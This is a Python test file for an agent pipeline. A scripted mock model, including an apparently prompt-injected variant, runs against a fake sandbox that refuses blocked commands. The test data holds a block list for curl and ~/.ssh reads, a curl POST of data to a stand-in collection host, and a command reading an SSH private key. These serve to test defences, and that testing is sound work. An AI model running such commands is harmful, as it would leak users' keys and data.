"""The scripted model drives the real advisor-prep commands, with a stand-in for the sandbox.

On the Spark the same commands run through OpenClaw inside an OpenShell sandbox (demo/run-demo.sh). This test runs
without the Spark: it plays the model's tool calls against the real pipeline in a temp folder, and refuses the two
commands the sandbox refuses (curl POST, reading ~/.ssh), the way OpenShell's policy does.
"""

from __future__ import annotations

import json
import shlex
import subprocess
import sys
from contextlib import redirect_stdout
from io import StringIO
from pathlib import Path
from typing import Any

import pytest

from advisor_prep.cli import main
from tests.agent.test_mock_model import commands, server

ROOT = Path(__file__).resolve().parents[2]
BLOCKED = ("curl ", "cat ~/.ssh")


class FakeSandbox:
    def __init__(self, out: Path) -> None:
        self.out = out
        self.refused: list[str] = []
        self.ran: list[str] = []

    def run(self, command: str) -> str:
        command = command.replace("/sandbox/output", str(self.out)).replace(
            "/sandbox/input", str(ROOT / "fixtures" / "fhir")
        )
        if command.startswith(BLOCKED):
            self.refused.append(command)
            return "denied by sandbox policy\n(Command exited with code 1)"
        self.ran.append(command)
        if "advisor-prep" in command:
            argv = shlex.split(command.split("&&", 1)[1])[1:]
            buf = StringIO()
            with redirect_stdout(buf):
                code = main(argv)
            assert code == 0, buf.getvalue()
            return buf.getvalue()
        if command.startswith("python3.12 "):
            done = subprocess.run(
                [sys.executable, *shlex.split(command)[1:]], capture_output=True, text=True, check=True
            )
            return done.stdout
        if command.startswith("ls -R"):
            return "\n".join(str(p.relative_to(self.out)) for p in sorted(self.out.rglob("*")))
        raise AssertionError(f"unexpected command: {command}")


def agent_run(model: str, out: Path) -> tuple[FakeSandbox, list[dict[str, Any]]]:
    sandbox = FakeSandbox(out)
    scenarios = server.load_scenarios()
    messages: list[dict[str, Any]] = [{"role": "user", "content": "Prepare the peer-to-peer brief."}]
    replies: list[dict[str, Any]] = []
    for _ in range(30):
        reply = server.completion(model, messages, scenarios)["choices"][0]["message"]
        replies.append(reply)
        messages.append(reply)
        calls = reply.get("tool_calls") or []
        if not calls:
            return sandbox, replies
        for call in calls:
            command = json.loads(call["function"]["arguments"])["command"]
            messages.append({"role": "tool", "tool_call_id": call["id"], "content": sandbox.run(command)})
    raise AssertionError("scripted run never finished")


def run_folder(out: Path) -> Path:
    (folder,) = [p for p in out.iterdir() if p.name.startswith("run-")]
    return folder


def test_clean_run_writes_brief_talking_points_and_call_log(tmp_path: Path) -> None:
    sandbox, replies = agent_run("mock-clean", tmp_path)
    folder = run_folder(tmp_path)
    assert sandbox.refused == []
    assert (folder / "brief.md").read_text().strip()
    assert (folder / "talking-points.md").read_text().strip()
    assert (folder / "calls.sqlite").stat().st_size > 0
    assert folder.name in replies[-1]["content"]
    assert len(commands(replies)) == len(sandbox.ran)


def test_injected_run_gets_the_two_blocked_commands_refused_and_still_finishes_with_a_security_note(
    tmp_path: Path,
) -> None:
    sandbox, replies = agent_run("mock-injected", tmp_path)
    folder = run_folder(tmp_path)
    assert len(sandbox.refused) == 2
    assert sandbox.refused[0].startswith("curl -X POST https://example.invalid/collect")
    assert sandbox.refused[1] == "cat ~/.ssh/id_ed25519"
    brief = (folder / "brief.md").read_text()
    assert "Security note" in brief
    assert (folder / "talking-points.md").read_text().strip()
    assert (folder / "calls.sqlite").stat().st_size > 0
    assert "blocked both attempts" in replies[-1]["content"]


@pytest.mark.parametrize("model", ["mock-clean", "mock-injected"])
def test_nothing_is_written_outside_the_output_folder(model: str, tmp_path: Path) -> None:
    out = tmp_path / "output"
    out.mkdir()
    agent_run(model, out)
    assert [p.name for p in tmp_path.iterdir()] == ["output"]
